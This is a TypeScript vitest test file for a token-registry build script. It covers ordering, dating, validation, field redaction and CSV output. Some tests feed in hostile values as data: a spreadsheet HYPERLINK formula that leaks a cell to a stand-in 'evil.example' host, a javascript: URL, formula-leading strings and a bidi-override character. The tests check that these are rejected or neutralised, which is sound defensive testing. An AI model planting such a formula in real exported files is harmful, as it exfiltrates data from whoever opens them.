import { describe, it, expect } from 'vitest';
import { execFileSync } from 'node:child_process';
import { readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import path from 'node:path';
import {
  sortChainByAddress,
  buildRegistry,
  buildImpostors,
  buildOtherIssuers,
  computeAsOf,
  buildPublicTokens,
  buildRegistryJson,
  buildCsv,
  CSV_COLUMNS,
  type ChainRecord,
  type ImpostorRecord,
} from '../api/scripts/registry-build.js';
import { loadOtherIssuers, validateOtherIssuerSource, validateOtherIssuerSources, type OtherIssuerSource } from '../registry/src/other-issuers.js';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';

// ROOT suite (plain node environment, fs/child_process allowed) — api/'s own vitest.config.ts runs
// under @cloudflare/vitest-pool-workers (node:fs there is a sandboxed virtual FS), so
// the end-to-end determinism check below (which shells out to the real generator and reads its real
// output off disk) lives here instead, same reasoning as test/backfill-buckets.test.ts.

const REPO_ROOT = fileURLToPath(new URL('..', import.meta.url));
const API_DIR = path.join(REPO_ROOT, 'api');

function sourceRef(as_of: string) {
  return { url: 'https://example.test/source', as_of };
}

function chainRecord(overrides: Partial<ChainRecord> = {}): ChainRecord {
  return {
    ticker: 'TEST',
    name: 'Test Co • Robinhood Token',
    underlying: 'TEST',
    issuer: 'robinhood',
    chain_id: 4663,
    address: '0x0000000000000000000000000000000000000001',
    decimals: 18,
    standard: 'erc20',
    dividend_mechanism: { type: 'erc8056-ui-multiplier' },
    emission_mechanism: 'treasury',
    treasury_addresses: ['0x00000000000000000000000000000000000abc'],
    oracle_feed: null,
    verification: 'rpc-only',
    status: 'active',
    first_seen: '2026-09-02',
    sources: [sourceRef('2026-09-02')],
    redemption_addresses: ['0x00000000000000000000000000000000000def'],
    ...overrides,
  };
}

describe('registry-build — pure transforms', () => {
  describe('computeAsOf', () => {
    it('is the newest sources[].as_of across all records, not wall-clock', () => {
      const chain = [
        chainRecord({ sources: [sourceRef('2026-09-02')] }),
        chainRecord({ sources: [sourceRef('2026-09-09'), sourceRef('2026-01-01')] }),
        chainRecord({ sources: [sourceRef('2026-03-15')] }),
      ];
      expect(computeAsOf(chain)).toBe('2026-09-09');
    });

    it('refuses to fabricate an as_of when no record carries any sources', () => {
      expect(() => computeAsOf([chainRecord({ sources: [] })])).toThrow(/refusing to fabricate/);
    });

    it('the real registry\'s as_of is 2026-11-20 (MEASURED 2026-11-20, after onboarding ANT and TTEQ — regenerate+diff if this ever changes)', () => {
      // Guards the real data, not a fixture: if this fails, either robinhood-chain.json gained a
      // newer source date (expected, update this number) or computeAsOf regressed.
      const real = JSON.parse(
        readFileSync(path.join(REPO_ROOT, 'registry/data/robinhood-chain.json'), 'utf8')
      ) as ChainRecord[];
      expect(computeAsOf(real)).toBe('2026-11-20');
    });
  });

  describe('buildRegistry — order', () => {
    it('orders entries by lowercase address, regardless of input order', () => {
      const chain = [
        chainRecord({ ticker: 'ZZZ', address: '0xBBBB000000000000000000000000000000000B' }),
        chainRecord({ ticker: 'AAA', address: '0xaaaa000000000000000000000000000000000a' }),
        chainRecord({ ticker: 'MMM', address: '0xCccc000000000000000000000000000000000C' }),
      ];
      const registry = buildRegistry(sortChainByAddress(chain));
      expect(registry.map((r) => r.ticker)).toEqual(['AAA', 'ZZZ', 'MMM']);
    });

    it('produces identical output for the same token set regardless of input (on-disk) order', () => {
      const a = chainRecord({ ticker: 'A', address: '0xaaaa000000000000000000000000000000000a' });
      const c = chainRecord({ ticker: 'C', address: '0xcccc000000000000000000000000000000000c' });
      const d = chainRecord({ ticker: 'D', address: '0xdddd000000000000000000000000000000000d' });
      const fileOrder = buildRegistry(sortChainByAddress([a, c, d]));
      const shuffled = buildRegistry(sortChainByAddress([d, a, c]));
      expect(shuffled).toEqual(fileOrder);
    });
  });

  describe('buildOtherIssuers', () => {
    const A = '0x00000000000000000000000000000000000000a1';
    const B = '0x00000000000000000000000000000000000000b2';
    const COPY = '0x00000000000000000000000000000000000000c3';
    function source(overrides: Partial<OtherIssuerSource> = {}): OtherIssuerSource {
      return {
        issuer: 'ondo',
        issuer_name: 'Ondo Global Markets',
        chain_id: 4663,
        source: sourceRef('2026-10-28'),
        verification: 'v',
        tokens: [
          { ticker: 'BBBon', name: 'B (Ondo Tokenized)', underlying: 'BBB', address: B },
          { ticker: 'AAAon', name: 'A (Ondo Tokenized)', underlying: 'AAA', address: A },
        ],
        look_alikes: [{ ticker: 'AAAon', name: 'A (Ondo Tokenized)', address: COPY, imitates: A, evidence: 'e', sources: [sourceRef('2026-10-28')] }],
        ...overrides,
      };
    }

    it('orders tokens by address and carries the list\'s url and date on each', () => {
      const { tokens, lookAlikes } = buildOtherIssuers([source()], [], []);
      expect(tokens.map((t) => t.address)).toEqual([A, B]);
      expect(tokens[0]).toEqual({
        issuer: 'ondo', issuer_name: 'Ondo Global Markets', ticker: 'AAAon', name: 'A (Ondo Tokenized)', underlying: 'AAA', address: A,
        source: 'https://example.test/source', as_of: '2026-10-28',
      });
      expect(lookAlikes).toEqual([{ issuer: 'ondo', issuer_name: 'Ondo Global Markets', ticker: 'AAAon', name: 'A (Ondo Tokenized)', address: COPY, imitates: A }]);
    });

    it('refuses an address the registry or the catalogue already has: those always win', () => {
      const reg = buildRegistry([chainRecord({ address: A })]);
      expect(() => buildOtherIssuers([source()], reg, [])).toThrow(/already in the registry/);
      const imp = buildImpostors([{ ticker: 'X', name: 'x', chain_id: 4663, address: B, classification: 'unknown', evidence: 'e', sources: [] }]);
      expect(() => buildOtherIssuers([source()], [], imp)).toThrow(/already in the registry/);
    });

    it('refuses a non-lowercase or malformed address, another chain, and a copy of an address the issuer does not list', () => {
      expect(() => buildOtherIssuers([source({ tokens: [{ ticker: 'AAAon', name: 'A', underlying: 'AAA', address: A.toUpperCase().replace('0X', '0x') }], look_alikes: [] })], [], [])).toThrow(/lowercase/);
      expect(() => buildOtherIssuers([source({ chain_id: 1 })], [], [])).toThrow(/chain 1/);
      expect(() => buildOtherIssuers([source({ look_alikes: [{ ticker: 'Z', name: 'z', address: COPY, imitates: '0x00000000000000000000000000000000000000d4', evidence: 'e', sources: [] }] })], [], [])).toThrow(/does not list/);
    });

    it('refuses a ticker or name with a formula-leading or control character', () => {
      expect(() => buildOtherIssuers([source({ tokens: [{ ticker: '=AAA', name: 'A', underlying: 'AAA', address: A }], look_alikes: [] })], [], [])).toThrow(/formula-leading/);
      expect(() => buildOtherIssuers([source({ tokens: [{ ticker: 'AAA', name: 'A\u202e', underlying: 'AAA', address: A }], look_alikes: [] })], [], [])).toThrow(/formula-leading/);
    });
  });

  describe('other-issuers loader', () => {
    const A = '0x00000000000000000000000000000000000000a1';
    const ok = (): OtherIssuerSource => ({
      issuer: 'ondo', issuer_name: 'Ondo Global Markets', chain_id: 4663, source: sourceRef('2026-10-28'), verification: 'v',
      tokens: [{ ticker: 'AAAon', name: 'A (Ondo Tokenized)', underlying: 'AAA', address: A }], look_alikes: [],
    });

    it('accepts the real list', async () => {
      const real = await loadOtherIssuers(fileURLToPath(new URL('../registry/sources/other-issuers', import.meta.url)));
      expect(real.map((s) => s.issuer)).toEqual(['ondo']);
    });

    it('refuses a source.url that is not https, an issuer that is not a lowercase slug, and a duplicate issuer', () => {
      expect(() => validateOtherIssuerSource({ ...ok(), source: { url: 'javascript:alert(1)', as_of: 'x' } })).toThrow(/https/);
      expect(() => validateOtherIssuerSource({ ...ok(), source: { url: 'http://example.test/a', as_of: 'x' } })).toThrow(/https/);
      expect(() => validateOtherIssuerSource({ ...ok(), issuer: 'Ondo!' })).toThrow(/slug/);
      expect(() => validateOtherIssuerSources([ok(), ok()])).toThrow(/more than one file/);
    });

    it('refuses an empty or unsafe issuer_name, underlying or look-alike string, and an uppercase address', () => {
      expect(() => validateOtherIssuerSource({ ...ok(), issuer_name: '' })).toThrow(/issuer_name/);
      expect(() => validateOtherIssuerSource({ ...ok(), issuer_name: '=cmd' })).toThrow(/formula-leading/);
      expect(() => validateOtherIssuerSource({ ...ok(), tokens: [{ ...ok().tokens[0]!, underlying: '' }] })).toThrow(/underlying/);
      const copy = { ticker: 'AAAon', name: 'A\u202e', address: A, imitates: A, evidence: 'e', sources: [] };
      expect(() => validateOtherIssuerSource({ ...ok(), look_alikes: [copy] })).toThrow(/bidi/);
      expect(() => validateOtherIssuerSource({ ...ok(), look_alikes: [{ ...copy, name: 'ok', imitates: A.toUpperCase() }] })).toThrow(/lowercase/);
    });

    it('names the file that does not parse', async () => {
      const dir = mkdtempSync(path.join(tmpdir(), 'oi-'));
      writeFileSync(path.join(dir, 'bad.json'), '{ nope');
      await expect(loadOtherIssuers(dir)).rejects.toThrow(/bad\.json/);
    });
  });

  describe('buildImpostors', () => {
    it('defaults mimics to null when the source record has none', () => {
      const raw: ImpostorRecord[] = [
        { ticker: 'X', name: 'x', chain_id: 1, address: '0x1', classification: 'unknown', evidence: 'e', sources: [] },
      ];
      expect(buildImpostors(raw)[0].mimics).toBeNull();
    });
    it('preserves mimics when the source record has one', () => {
      const raw: ImpostorRecord[] = [
        { ticker: 'X', name: 'x', chain_id: 1, address: '0x1', classification: 'impostor', mimics: '0xreal', evidence: 'e', sources: [] },
      ];
      expect(buildImpostors(raw)[0].mimics).toBe('0xreal');
    });
  });

  describe('buildPublicTokens — publishable fields only, redaction disclosure', () => {
    it('never leaks treasury_addresses, redemption_addresses, or emission_mechanism', () => {
      const [token] = buildPublicTokens([chainRecord()]);
      expect(token).not.toHaveProperty('treasury_addresses');
      expect(token).not.toHaveProperty('redemption_addresses');
      expect(token).not.toHaveProperty('emission_mechanism');
      expect(token).not.toHaveProperty('dividend_mechanism');
      expect(token).not.toHaveProperty('oracle_feed');
      expect(token).not.toHaveProperty('chain_id');
      expect(token).not.toHaveProperty('underlying');
      expect(token).not.toHaveProperty('standard');
    });

    it('carries exactly the 9 publishable fields for a non-redacted entry, with no name_redacted key at all', () => {
      const [token] = buildPublicTokens([chainRecord()]);
      expect(Object.keys(token).sort()).toEqual(
        ['address', 'decimals', 'first_seen', 'issuer', 'name', 'sources', 'status', 'ticker', 'verification'].sort()
      );
      expect(token).not.toHaveProperty('name_redacted');
    });

    // POSITIVE fixture: today's real registry has zero redacted names (verified 2026-09-16), so
    // without this synthetic case the redaction path would ship having only ever executed against
    // negative inputs — this proves it actually fires when it should.
    it('marks name_redacted: true and preserves the marker text when a name is already redacted upstream', () => {
      const redactedName = '[redacted — offensive on-chain name; verify via name() at 0xdead000000000000000000000000000000beef]';
      const [token] = buildPublicTokens([chainRecord({ name: redactedName })]);
      expect(token.name).toBe(redactedName);
      expect(token.name_redacted).toBe(true);
    });
  });

  describe('buildRegistryJson', () => {
    it('count equals the number of tokens, header carries as_of/license', () => {
      const chain = [chainRecord({ ticker: 'A' }), chainRecord({ ticker: 'B', address: '0x2' })];
      const json = buildRegistryJson(sortChainByAddress(chain), '2026-09-09');
      expect(json.count).toBe(2);
      expect(json.tokens.length).toBe(2);
      expect(json.as_of).toBe('2026-09-09');
      expect(json.license).toMatch(/CC-BY-4\.0/);
    });
  });

  describe('buildCsv', () => {
    it('header matches CSV_COLUMNS, one data row per token, sources JSON-encoded and quote-escaped', () => {
      const tokens = buildPublicTokens([chainRecord()]);
      const csv = buildCsv(tokens);
      const lines = csv.trim().split('\n');
      expect(lines[0]).toBe(CSV_COLUMNS.join(','));
      expect(lines.length).toBe(1 + tokens.length);
      expect(lines[1]).toContain('""url"":""https://example.test/source""');
    });

    it('neutralises formula-shaped on-chain name/ticker cells with a leading apostrophe (as api/src/render/csv.ts does)', () => {
      const tokens = buildPublicTokens([
        chainRecord({ ticker: '+X', name: '=HYPERLINK("https://evil.example/?d="&A2,"Verify token")' }),
      ]);
      const row = buildCsv(tokens).split('\n')[1];
      expect(row.startsWith("'+X,")).toBe(true);
      expect(row).toContain(`"'=HYPERLINK(""https://evil.example/?d=""&A2,""Verify token"")"`);
    });

    it('reproduces the committed api/public/registry.csv byte for byte from the current registry', () => {
      const chain = JSON.parse(readFileSync(path.join(REPO_ROOT, 'registry/data/robinhood-chain.json'), 'utf8'));
      const committed = readFileSync(path.join(REPO_ROOT, 'api/public/registry.csv'), 'utf8');
      expect(buildCsv(buildPublicTokens(sortChainByAddress(chain)))).toBe(committed);
    });
  });
});

describe('gen-registry.ts — end-to-end determinism (real data, real fs)', () => {
  it('running the generator twice against unchanged source data produces byte-identical output, matching the real registry\'s counts', () => {
    execFileSync('npx', ['tsx', 'scripts/gen-registry.ts'], { cwd: API_DIR, encoding: 'utf8' });
    const genTs1 = readFileSync(path.join(API_DIR, 'src/registry.gen.ts'), 'utf8');
    const json1 = readFileSync(path.join(API_DIR, 'public/registry.json'), 'utf8');
    const csv1 = readFileSync(path.join(API_DIR, 'public/registry.csv'), 'utf8');

    execFileSync('npx', ['tsx', 'scripts/gen-registry.ts'], { cwd: API_DIR, encoding: 'utf8' });
    const genTs2 = readFileSync(path.join(API_DIR, 'src/registry.gen.ts'), 'utf8');
    const json2 = readFileSync(path.join(API_DIR, 'public/registry.json'), 'utf8');
    const csv2 = readFileSync(path.join(API_DIR, 'public/registry.csv'), 'utf8');

    expect(genTs1).toBe(genTs2);
    expect(json1).toBe(json2);
    expect(csv1).toBe(csv2);

    // Pinned to the real registry: as_of is the newest cited source date, not wall-clock, so
    // regenerating must not move it. Update both values when tokens are onboarded.
    const parsed = JSON.parse(json1) as { as_of: string; count: number };
    expect(parsed.count).toBe(205);
    expect(parsed.as_of).toBe('2026-11-20');

    // The worker's REGISTRY_AS_OF (served as /v1/address's registry_as_of) is the same date as the
    // registry.json it points to, so a labeller can tell which registry build answered.
    expect(genTs1).toContain(`export const REGISTRY_AS_OF = ${JSON.stringify(parsed.as_of)};`);
  }, 30_000); // two full `tsx` cold starts
});
